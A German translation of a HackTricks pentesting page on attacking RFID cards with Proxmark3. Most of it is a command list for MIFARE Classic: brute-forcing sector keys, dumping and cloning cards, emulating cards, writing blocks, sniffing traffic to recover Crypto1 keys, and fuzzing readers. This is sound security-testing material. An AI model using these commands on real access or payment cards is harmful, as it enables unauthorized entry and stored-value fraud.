# Proxmark 3

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="attacking-rfid-systems-with-proxmark3"></span>RFID-Systeme mit Proxmark3 angreifen

Installieren Sie den aktiv gepflegten RRG/Iceman-Proxmark3-Client und die passende Firmware. Prüfen Sie anschließend die Befehlssyntax für diese Version, da sich die unten gezeigten älteren Befehle geändert haben können.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="attacking-mifare-classic-1kb"></span>MIFARE Classic 1KB angreifen

MIFARE Classic 1K hat **16 Sektoren** mit jeweils **4 Blöcken** à **16 Byte**. Herstellerblock 0 enthält die UID- und Herstellerdaten und ist auf echten NXP-Karten schreibgeschützt. Bei speziellen Klon- oder „Magic“-Karten kann er sich möglicherweise überschreiben lassen.<sup>[[1]](#references)[[2]](#references)</sup>\
Für den Zugriff auf jeden Sektor benötigen Sie **2 Schlüssel** (**A** und **B**), die in **Block 3 jedes Sektors** (Sektor-Trailer) gespeichert sind. Im Sektor-Trailer sind außerdem die **Zugriffsbits** gespeichert, die mithilfe der beiden Schlüssel die **Lese- und Schreibberechtigungen** für **jeden Block** festlegen.\
Zwei Schlüssel sind beispielsweise dann nützlich, wenn der erste das Lesen und der zweite das Schreiben erlaubt.

Es lassen sich mehrere Angriffe durchführen

```bash
proxmark3> hf mf #List attacks

proxmark3> hf mf chk *1 ? t ./client/default_keys.dic #Keys bruteforce
proxmark3> hf mf fchk 1 t # Improved keys BF

proxmark3> hf mf rdbl 0 A FFFFFFFFFFFF # Read block 0 with the key
proxmark3> hf mf rdsc 0 A FFFFFFFFFFFF # Read sector 0 with the key

proxmark3> hf mf dump 1 # Dump the information of the card (using creds inside dumpkeys.bin)
proxmark3> hf mf restore # Copy data to a new card
proxmark3> hf mf eload hf-mf-B46F6F79-data # Simulate card using dump
proxmark3> hf mf sim *1 u 8c61b5b4 # Simulate card using memory

proxmark3> hf mf eset 01 000102030405060708090a0b0c0d0e0f # Write those bytes to block 1
proxmark3> hf mf eget 01 # Read block 1
proxmark3> hf mf wrbl 01 B FFFFFFFFFFFF 000102030405060708090a0b0c0d0e0f # Write to the card
```

Mit Proxmark3 lassen sich auch andere Aktionen durchführen, etwa das **Abhören** der **Kommunikation zwischen Tag und Lesegerät** , um nach vertraulichen Daten zu suchen. Bei dieser Karte könnten Sie einfach die Kommunikation mitschneiden und den verwendeten Schlüssel berechnen, da die **verwendeten kryptografischen Verfahren schwach sind** . Wenn Klartext und Chiffretext bekannt sind, lässt er sich berechnen (Tool `mfkey64`).<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="mifare-classic-quick-workflow-for-stored-value-abuse"></span>Schnellablauf für den Missbrauch gespeicherter Werte auf MIFARE Classic

Die Abfolge zur Schlüsselwiederherstellung, zum Abgleichen von Guthaben, zur Prüfung des Integritätsfelds und zum Klonen der UID – einschließlich des Protokolls des Proxmark3-Clients und der Einschränkungen von Magic-Karten – finden Sie unter [Offline-Manipulation gespeicherter Werte auf MIFARE Classic](pentesting-rfid.md#mifare-classic-offline-stored-value-tampering-broken-crypto1).

### <span class="translation-source-anchor" id="raw-commands"></span>Raw-Befehle

IoT-Systeme verwenden manchmal **Tags ohne Marke oder ohne kommerziellen Anbieter**. In diesem Fall können Sie mit Proxmark3 eigene **Raw-Befehle an die Tags senden**.

```bash
proxmark3> hf search UID : 80 55 4b 6c ATQA : 00 04
SAK : 08 [2]
TYPE : NXP MIFARE CLASSIC 1k | Plus 2k SL1
  proprietary non iso14443-4 card found, RATS not supported
  No chinese magic backdoor command detected
  Prng detection: WEAK
  Valid ISO14443A Tag Found - Quitting Search
```

Mit diesen Informationen können Sie versuchen, nach Informationen zur Karte und zur Kommunikation mit ihr zu suchen. Proxmark3 kann Raw-Befehle senden, zum Beispiel: `hf 14a raw -p -b 7 26`

### <span class="translation-source-anchor" id="scripts"></span>Skripte

Die Proxmark3-Software enthält eine vorinstallierte Liste von **Automatisierungsskripten** , mit denen Sie einfache Aufgaben ausführen können. Mit dem Befehl `script list` rufen Sie die vollständige Liste ab. Führen Sie anschließend mit dem Befehl `script run` das gewünschte Skript aus:

```
proxmark3> script run mfkeys
```

Sie können ein Skript erstellen, um **Tag-Lesegeräte einem Fuzzing-Test zu unterziehen**. Kopieren Sie dazu die Daten einer **gültigen Karte** und schreiben Sie ein **Lua-Skript** , das ein oder mehrere zufällige **Bytes** **randomisiert** und bei jeder Iteration prüft, ob das **Lesegerät abstürzt** .

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Proxmark3-Wiki: HF MIFARE](https://github.com/RfidResearchGroup/proxmark3/wiki/HF-Mifare)
- [2] [Proxmark3-Wiki: HF-Magic-Karten](https://github.com/RfidResearchGroup/proxmark3/wiki/HF-Magic-cards)
- [3] [NXP-Erklärung zu MIFARE Classic Crypto1](https://www.mifare.net/en/products/chip-card-ics/mifare-classic/security-statement-on-crypto1-implementations/)
- [4] [Ausnutzung einer NFC-Karten-Schwachstelle in KioSoft Stored Value (SEC Consult)](https://sec-consult.com/vulnerability-lab/advisory/nfc-card-vulnerability-exploitation-leading-to-free-top-up-kiosoft-payment-solution/)
- [5] [RRG/Iceman Proxmark3 – Installation unter Linux](https://github.com/RfidResearchGroup/proxmark3/blob/master/doc/md/Installation_Instructions/Linux-Installation-Instructions.md)

{{#include ../../banners/hacktricks-training.md}}
